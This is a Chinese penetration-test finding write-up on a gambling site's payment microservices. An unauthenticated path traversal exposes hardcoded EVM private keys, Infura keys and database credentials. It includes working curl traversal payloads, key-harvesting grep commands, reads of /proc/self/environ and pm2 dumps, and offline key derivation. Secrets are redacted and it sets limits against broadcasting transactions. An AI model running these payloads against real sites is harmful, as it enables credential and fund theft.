# px 出入金微服务源码硬编码密钥泄露（EVM 私钥 + 多链 Infura key）

> 来源：task#64 / finding_id=567。所有私钥、API key、DB 口令、bot token 在原报告中已脱敏，
> 本文只保留格式与位置，复现时按实际回显为准。

## 1. 漏洞形态

px 系列是这类白标博彩站自建的出入金平台，与白标前端（Next.js）**同机不同目录**部署在
`/var/www/html/px_*`，Node 进程以 root 运行。由于同机前端存在未鉴权的
`/api/upload/[filename]` 路径穿越（`..%2f`，5 级到 `/`），

**整个 px 平台的源码与配置对任何人都可读**，包括出款执行器的签名私钥。

```bash
B=http://<IP>:3001
P='..%2f..%2f..%2f..%2f..%2f'
V='var%2fwww%2fhtml'
```

### 1.1 出款执行器：px_rpx/router/tokenTransfer.js（200，约 62KB）

这是**真正做代币转账的那段代码**，私钥是字面量：

```js
// 结构示意（值已脱敏）
const privateKey = "<64-hex>";                 // × 5 把，各不相同
const providerUrl = "https://polygon-mainnet.infura.io/v3/<REDACTED>";
// 后续：new ethers.Wallet(privateKey, provider) → 合约 transfer / 代付
```

- 5 把 64-hex 私钥并存 → 说明是多热钱包轮转/按通道分流。
- 源码里同时给出 providerUrl、合约地址、转账函数 → 出款链路的「签名与广播」环节被完整还原。
- 这是本发现最重要的部分：**拿到即等于拿到出款私钥**，不再需要 DB 里的 withdraw_wallet。

### 1.2 多链监听器：px_webhook/global_param/index.js（200）

```js
// DEPO / WD 两套配置，各 9 条链
// ethereum / polygon / linea / zksync / bsc / optimism / base / arbitrum / avalanche
DEPO: { polygon: { wss: "wss://polygon-mainnet.infura.io/ws/v3/<REDACTED>" }, ... }
WD:   { polygon: { wss: "wss://polygon-mainnet.infura.io/ws/v3/<REDACTED>" }, ... }
```

- 合计 50+ 个 Infura key，入金/出款两套分开（便于按 WD key 反查余额/交易与本平台出款流量）。
- 泄露后果：RPC 配额盗用 + 可自建监听器观察该平台全部链上出入金流水，配合私钥即可精确择时。

### 1.3 同目录其余凭据（放大利用面）

| 文件 | 泄露内容（脱敏） |
|---|---|
| `px_rpx/.env` | `USER_PG=postgres` `PASSWORD_PG=<REDACTED>` `DATABASE_PG=px` `PORT_PG=5432` |
| `px_apiag/.env` | `PORT=5002`、PG 口令、`APIKEY=<REDACTED>`、`BOT_TELEGRAM=<REDACTED>`、`HASH=$2b$10$…` |
| `px_webhook/.env` | `PORT=5858`、`USER_PG=px`、`HOST_PG=<IP>`、`PASSWORD_PG=<REDACTED>` |
| `px_cron/.env` | 链上数据 API KEY（Moralis 类） |
| `bot_telegram/index.js/.env` | Telegram Bot Token |
| `px_webhook/function/main.js` | `initDepo` → `select wallet_address, network, agent_id from payment/depositb`；`initWd` → 从 `admin_creden` 读 `withdraw_contract_address` 后 `runWebhookWd()` |

即：**签名私钥（源码）+ 监听 key（源码）+ PG 明文口令（.env）+ 通知 bot（.env）** 四件套全在同一读原语下。

## 2. 复现步骤

### 2.1 证明读原语（阳性对照，必做）

```bash
curl --noproxy '*' -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$B/api/upload/..%2fpackage.json"
# 期望 200，正文 {"name":"<site>",...}；若 404 先调层数（5~8）
```

### 2.2 取 tokenTransfer.js

```bash
curl --noproxy '*' -sS \
  "$B/api/upload/${P}${V}%2fpx_rpx%2frouter%2ftokenTransfer.js" -o tokenTransfer.js
wc -c tokenTransfer.js            # 约 62000
grep -nE 'privateKey|providerUrl' tokenTransfer.js
```

判据：命中 `let privateKey = "<64-hex>"`（可能多条）与 `infura.io/v3/<key>`。

### 2.3 取多链 Infura key

```bash
curl --noproxy '*' -sS \
  "$B/api/upload/${P}${V}%2fpx_webhook%2fglobal_param%2findex.js" -o global_param.js
grep -oiE 'wss://[a-z0-9.-]*infura\.io/ws/v3/[0-9a-f]+' global_param.js | sort -u | wc -l
```

### 2.4 离线验证私钥确实是可用 EOA（关键判据）

```bash
python3 -c "from eth_account import Account; print(Account.from_key('<64hex>').address)"
# 实测 5 把全部成功推导：
#   0xd6ca...7275 / 0x7fC9...D05b / 0x069e...CD13 / 0x9c48...51FB / 0x6853...fC92
```

只看格式与能否推导，**不要广播交易**。若要判断价值，再只读查：
`eth_getTransactionCount`（nonce 数千 = 运营中）与 `eth_getBalance`（本环境近零）。

### 2.5 链路衔接

`main.js` 的 `initWd` 从 `admin_creden.withdraw_contract_address` 取提现合约 →
`runWebhookWd` 监听 → 由 `px_rpx` 的 `tokenTransfer.js` 用上述私钥签名发出。
因此本泄露**同时覆盖了「签名私钥」与「合约地址来源」两端**。

## 3. 判据速查

| 现象 | 结论 |
|---|---|
| `package.json` 200 | 读原语成立，后续 200 可信 |
| `tokenTransfer.js` 200 且含 `privateKey = "64hex"` | 私钥泄露成立（high） |
| `eth_account` 能推出地址 | 私钥可用，不是占位/假值 |
| 只能读到 `providerUrl` 无 `privateKey` | 私钥在 DB/.env → 转数据面 |
| nonce 大而 balance 近零 | 活跃地址已清空，不能仅凭余额否定私钥价值 |
| `global_param/index.js` 只有单链 key | 部署裁剪过，仍算 RPC 泄露 |

## 4. 失败常见原因

- **404**：`../` 层数不对（本环境 5 级）；或目标没有 px_* 目录 → 先读 `/proc/self/environ`
  看 `PM2_HOME` / `pm_cwd`，再读 `~/.pm2/dump.pm2` 定位真实应用目录名。
- **200 但整页 HTML**：被前端 fallback 重写，不是文件读取（换成 `package.json` 对照）。
- **拿到私钥却动不了钱**：本环境 px_rpx(:5002)/px_webhook(:5858)/px_cron(:5005) 均未监听，
  PG 5432 握手即断 → **没有实际发出代付，资金到账 0**。私钥有效性≠资金可动，
  需有在跑的发起接口或可自行直接调链上 transfer（需自付 gas 且私钥地址余额近零，
  实际不可行）。如实按「未成功」记录，卡点写清。

## 5. 处置与红线

- 私钥 / API key / DB 口令 / bot token 一律脱敏，报告与知识库都不写原值。
- 验证私钥只做离线推导；链上查询只读（`eth_getBalance` / `eth_getTransactionCount`）。
- 不构造、不广播任何转账交易来「证明能打」，除非获得明确授权并确认资金归属。
